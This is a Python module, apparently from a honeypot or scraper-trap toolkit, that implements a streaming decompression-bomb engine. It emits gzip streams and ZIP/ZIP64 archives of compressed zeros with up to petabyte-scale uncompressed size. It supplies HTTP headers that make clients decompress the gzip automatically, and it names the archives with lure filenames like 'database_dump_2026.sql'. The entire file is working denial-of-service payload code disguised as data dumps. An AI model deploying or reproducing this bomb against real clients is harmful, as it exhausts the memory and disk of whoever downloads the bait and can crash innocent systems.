"""Trap 1: O(1)-RAM Streaming Decompression Bomb (Gzip & Streaming ZIP64).

Streams maximally compressed zero-blocks on the fly so the uncompressed payload
never exists in RAM or on disk — achieving ~1,000:1 expansion ratio up to
configurable petabyte-scale ceilings while holding constant <64 KB memory.
"""

from __future__ import annotations

import asyncio
import gzip
import struct
import time
import zlib
from typing import AsyncIterator, Callable, Iterator, Optional, Tuple

from ..config import ZipBombConfig


class ZipBombEngine:
    """Generates RFC-1952 gzip streams and PKWARE ZIP64 streaming archives in O(1) RAM."""

    def __init__(self, config: ZipBombConfig) -> None:
        self._cfg = config
        self._block_uncompressed = max(65_536, int(config.block_uncompressed_bytes))

        # Precompute ONE maximally compressed RFC-1952 gzip member (~1 KB -> 1 MiB uncompressed).
        # Per RFC 1952, concatenated gzip members form a single valid gzip stream.
        zeros = b"\x00" * self._block_uncompressed
        self._gzip_member: bytes = gzip.compress(zeros, compresslevel=9)
        self._gzip_member_len = len(self._gzip_member)

        # Precompute raw deflate sync-flushed block for streaming ZIP archives.
        # We compute a reusable raw-deflate block using a fresh compressor per ZIP stream
        # OR fast precomputed deflate zero-chunks with exact CRC32 tracking.
        self._zero_block_crc = zlib.crc32(zeros) & 0xFFFFFFFF

    @property
    def compression_ratio(self) -> float:
        return round(self._block_uncompressed / max(1, self._gzip_member_len), 1)

    @property
    def block_uncompressed_bytes(self) -> int:
        return self._block_uncompressed

    @property
    def block_compressed_bytes(self) -> int:
        return self._gzip_member_len

    def headers_for(self, fmt: str = "gzip", filename: str = "backup.sql") -> list[Tuple[str, str]]:
        if fmt == "zip":
            safe_name = filename if filename.endswith(".zip") else f"{filename}.zip"
            return [
                ("Content-Type", "application/zip"),
                ("Content-Disposition", f'attachment; filename="{safe_name}"'),
                ("Cache-Control", "no-store"),
                ("X-Content-Type-Options", "nosniff"),
            ]
        # HTTP gzip bomb: Content-Encoding: gzip transparently decompresses inside HTTP clients!
        return [
            ("Content-Type", "text/plain; charset=utf-8"),
            ("Content-Encoding", "gzip"),
            ("Cache-Control", "no-store"),
            ("Vary", "Accept-Encoding"),
        ]

    def _chunk_count(self, max_uncompressed_bytes: Optional[int] = None) -> int:
        limit = (
            self._cfg.max_uncompressed_bytes
            if max_uncompressed_bytes is None
            else max_uncompressed_bytes
        )
        return max(1, (limit + self._block_uncompressed - 1) // self._block_uncompressed)

    # ------------------------------------------------------------------
    # Synchronous Generators (Flask / WSGI)
    # ------------------------------------------------------------------
    def stream_gzip_sync(
        self,
        max_uncompressed_bytes: Optional[int] = None,
        on_finish: Optional[Callable[[int, int, float], None]] = None,
    ) -> Iterator[bytes]:
        total_chunks = self._chunk_count(max_uncompressed_bytes)
        delay_s = max(0.0, self._cfg.chunk_delay_ms / 1000.0)
        started = time.monotonic()
        virtual_sent = 0
        wire_sent = 0
        member = self._gzip_member
        try:
            for _ in range(total_chunks):
                yield member
                virtual_sent += self._block_uncompressed
                wire_sent += self._gzip_member_len
                if delay_s > 0:
                    time.sleep(delay_s)
        finally:
            if on_finish:
                on_finish(virtual_sent, wire_sent, time.monotonic() - started)

    def stream_zip_sync(
        self,
        inner_filename: str = "database_dump_2026.sql",
        max_uncompressed_bytes: Optional[int] = None,
        on_finish: Optional[Callable[[int, int, float], None]] = None,
    ) -> Iterator[bytes]:
        """Streams a valid PKWARE ZIP archive (with Data Descriptor) in O(1) RAM."""
        total_chunks = self._chunk_count(max_uncompressed_bytes)
        delay_s = max(0.0, self._cfg.chunk_delay_ms / 1000.0)
        started = time.monotonic()
        virtual_sent = 0
        wire_sent = 0

        fname_bytes = inner_filename.encode("utf-8")
        # Use ZIP64 when total uncompressed exceeds 4 GiB - 1
        use_zip64 = (total_chunks * self._block_uncompressed) >= 0xFFFFFFFF

        # Local File Header (flag bit 3 = 0x0008 -> sizes & CRC follow in Data Descriptor)
        version_needed = 45 if use_zip64 else 20
        lfh = struct.pack(
            "<IHHHHHIIIHH",
            0x04034B50,      # Local file header signature
            version_needed,  # Version needed to extract
            0x0008,          # General purpose bit flag (bit 3: data descriptor)
            8,               # Compression method: Deflate
            0,               # Mod time
            0x5A21,          # Mod date (2025-01-01)
            0,               # CRC-32 (deferred to data descriptor)
            0,               # Compressed size (deferred)
            0,               # Uncompressed size (deferred)
            len(fname_bytes),
            0,               # Extra field length
        ) + fname_bytes

        compressor = zlib.compressobj(level=9, method=zlib.DEFLATED, wbits=-15)
        zeros = b"\x00" * self._block_uncompressed
        crc = 0
        comp_size = 0

        try:
            yield lfh
            wire_sent += len(lfh)

            for _ in range(total_chunks):
                crc = zlib.crc32(zeros, crc) & 0xFFFFFFFF
                compressed = compressor.compress(zeros)
                virtual_sent += self._block_uncompressed
                if compressed:
                    comp_size += len(compressed)
                    wire_sent += len(compressed)
                    yield compressed
                if delay_s > 0:
                    time.sleep(delay_s)

            tail = compressor.flush(zlib.Z_FINISH)
            if tail:
                comp_size += len(tail)
                wire_sent += len(tail)
                yield tail

            # Data Descriptor + Central Directory + EOCD
            trailer = _build_zip_trailer(
                fname_bytes=fname_bytes,
                crc=crc,
                comp_size=comp_size,
                uncomp_size=virtual_sent,
                lfh_len=len(lfh),
                use_zip64=use_zip64,
            )
            wire_sent += len(trailer)
            yield trailer
        finally:
            if on_finish:
                on_finish(virtual_sent, wire_sent, time.monotonic() - started)

    # ------------------------------------------------------------------
    # Async Generators (FastAPI / Starlette / ASGI)
    # ------------------------------------------------------------------
    async def stream_gzip_async(
        self,
        max_uncompressed_bytes: Optional[int] = None,
        on_finish: Optional[Callable[[int, int, float], None]] = None,
    ) -> AsyncIterator[bytes]:
        total_chunks = self._chunk_count(max_uncompressed_bytes)
        delay_s = max(0.0, self._cfg.chunk_delay_ms / 1000.0)
        started = time.monotonic()
        virtual_sent = 0
        wire_sent = 0
        member = self._gzip_member
        try:
            for _ in range(total_chunks):
                yield member
                virtual_sent += self._block_uncompressed
                wire_sent += self._gzip_member_len
                if delay_s > 0:
                    await asyncio.sleep(delay_s)
                else:
                    await asyncio.sleep(0)
        finally:
            if on_finish:
                on_finish(virtual_sent, wire_sent, time.monotonic() - started)

    async def stream_zip_async(
        self,
        inner_filename: str = "database_dump_2026.sql",
        max_uncompressed_bytes: Optional[int] = None,
        on_finish: Optional[Callable[[int, int, float], None]] = None,
    ) -> AsyncIterator[bytes]:
        total_chunks = self._chunk_count(max_uncompressed_bytes)
        delay_s = max(0.0, self._cfg.chunk_delay_ms / 1000.0)
        started = time.monotonic()
        virtual_sent = 0
        wire_sent = 0

        fname_bytes = inner_filename.encode("utf-8")
        use_zip64 = (total_chunks * self._block_uncompressed) >= 0xFFFFFFFF
        version_needed = 45 if use_zip64 else 20

        lfh = struct.pack(
            "<IHHHHHIIIHH",
            0x04034B50,
            version_needed,
            0x0008,
            8,
            0,
            0x5A21,
            0,
            0,
            0,
            len(fname_bytes),
            0,
        ) + fname_bytes

        compressor = zlib.compressobj(level=9, method=zlib.DEFLATED, wbits=-15)
        zeros = b"\x00" * self._block_uncompressed
        crc = 0
        comp_size = 0

        try:
            yield lfh
            wire_sent += len(lfh)

            for _ in range(total_chunks):
                crc = zlib.crc32(zeros, crc) & 0xFFFFFFFF
                compressed = compressor.compress(zeros)
                virtual_sent += self._block_uncompressed
                if compressed:
                    comp_size += len(compressed)
                    wire_sent += len(compressed)
                    yield compressed
                if delay_s > 0:
                    await asyncio.sleep(delay_s)
                else:
                    await asyncio.sleep(0)

            tail = compressor.flush(zlib.Z_FINISH)
            if tail:
                comp_size += len(tail)
                wire_sent += len(tail)
                yield tail

            trailer = _build_zip_trailer(
                fname_bytes=fname_bytes,
                crc=crc,
                comp_size=comp_size,
                uncomp_size=virtual_sent,
                lfh_len=len(lfh),
                use_zip64=use_zip64,
            )
            wire_sent += len(trailer)
            yield trailer
        finally:
            if on_finish:
                on_finish(virtual_sent, wire_sent, time.monotonic() - started)


def _build_zip_trailer(
    fname_bytes: bytes,
    crc: int,
    comp_size: int,
    uncomp_size: int,
    lfh_len: int,
    use_zip64: bool,
) -> bytes:
    """Builds the Data Descriptor, Central Directory Header, and EOCD (standard or ZIP64)."""
    if use_zip64:
        dd = struct.pack("<IIQQ", 0x08074B50, crc, comp_size, uncomp_size)
        cd_offset = lfh_len + comp_size + len(dd)
        extra64 = struct.pack("<HHQQ", 0x0001, 16, uncomp_size, comp_size)
        cdh = (
            struct.pack(
                "<IHHHHHHIIIHHHHHII",
                0x02014B50,
                45,
                45,
                0x0008,
                8,
                0,
                0x5A21,
                crc,
                0xFFFFFFFF,
                0xFFFFFFFF,
                len(fname_bytes),
                len(extra64),
                0,
                0,
                0,
                0,
                0,
            )
            + fname_bytes
            + extra64
        )
        eocd64_offset = cd_offset + len(cdh)
        eocd64 = struct.pack(
            "<IQHHIIQQQQ",
            0x06064B50,
            44,
            45,
            45,
            0,
            0,
            1,
            1,
            len(cdh),
            cd_offset,
        )
        locator64 = struct.pack("<IIQI", 0x07064B50, 0, eocd64_offset, 1)
        eocd = struct.pack(
            "<IHHHHIIH",
            0x06054B50,
            0,
            0,
            0xFFFF,
            0xFFFF,
            len(cdh),
            0xFFFFFFFF,
            0,
        )
        return dd + cdh + eocd64 + locator64 + eocd

    dd = struct.pack("<IIII", 0x08074B50, crc, comp_size, uncomp_size)
    cd_offset = lfh_len + comp_size + len(dd)
    cdh = (
        struct.pack(
            "<IHHHHHHIIIHHHHHII",
            0x02014B50,
            20,
            20,
            0x0008,
            8,
            0,
            0x5A21,
            crc,
            comp_size,
            uncomp_size,
            len(fname_bytes),
            0,
            0,
            0,
            0,
            0,
            0,
        )
        + fname_bytes
    )
    eocd = struct.pack(
        "<IHHHHIIH",
        0x06054B50,
        0,
        0,
        1,
        1,
        len(cdh),
        cd_offset,
        0,
    )
    return dd + cdh + eocd
